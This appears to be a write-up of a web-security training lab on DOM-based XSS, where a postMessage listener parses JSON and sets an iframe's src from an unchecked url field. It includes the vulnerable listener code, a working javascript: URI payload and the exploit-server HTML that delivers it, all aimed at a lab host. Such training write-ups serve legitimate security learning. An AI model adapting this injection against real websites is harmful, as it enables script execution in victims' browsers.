# Lab 3 — DOM-based: DOM XSS using web messages and JSON.parse

**Level:** Practitioner | **Status:** Solved

## The setup

Goal: call `print()` again, but this time the page parses the incoming message as JSON. Listener (homepage, inline `<script>` again):

```js
window.addEventListener('message', function(e) {
    var iframe = document.createElement('iframe'), ACMEplayer = {element: iframe}, d;
    document.body.appendChild(iframe);
    try {
        d = JSON.parse(e.data);
    } catch(e) {
        return;
    }
    switch(d.type) {
        case "page-load":
            ACMEplayer.element.scrollIntoView();
            break;
        case "load-channel":
            ACMEplayer.element.src = d.url;
            break;
        case "player-height-changed":
            ACMEplayer.element.style.width = d.width + "px";
            ACMEplayer.element.style.height = d.height + "px";
            break;
    }
}, false);
```

## Why it worked

- Still no origin check.
- `e.data` is parsed as JSON into `d` — the message **has to be valid JSON**, or `JSON.parse` throws and the whole listener bails out via the `catch`.
- The real sink is gated behind `d.type`: the `"load-channel"` case does `ACMEplayer.element.src = d.url` — setting a freshly-created iframe's `src` to an attacker-controlled URL, with zero validation.

## Payload

```js
postMessage(JSON.stringify({
    type: 'load-channel',
    url: 'javascript:print()'
}), '*')
```

No filter to bypass here (unlike Lab 2) — a plain `javascript:print()` URI works directly as the iframe's `src`.

## Exploit server body

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="exploit()"></iframe>

<script>
    function exploit() {
        var iframe = document.querySelector('iframe');
        iframe.contentWindow.postMessage(JSON.stringify({
            type: 'load-channel',
            url: 'javascript:print()'
        }), '*');
    }
</script>
```

## Mistake corrected along the way

First attempt reused the previous lab's `//http://`-suffix trick with a **non-JSON string** (`'JSON:print()//http://'`). Two separate problems: that trick was specific to beating an `indexOf('http:')` filter that doesn't exist in this listener, and the message has to actually parse as JSON or it's silently discarded before any sink is reached.

## General lesson

When a `message` listener does `JSON.parse(e.data)`, always check: (a) what fields/types the code branches on afterward — the real sink is usually gated behind a specific `type`/`case` value — and (b) whether each "mode" has its own independent sanitization. Don't assume a bypass technique from one message type carries over to another within the same listener.

---

[← Lab 2](./lab-02.md) · [All DOM-based labs](./README.md) · [Lab 4 →](./lab-04.md)
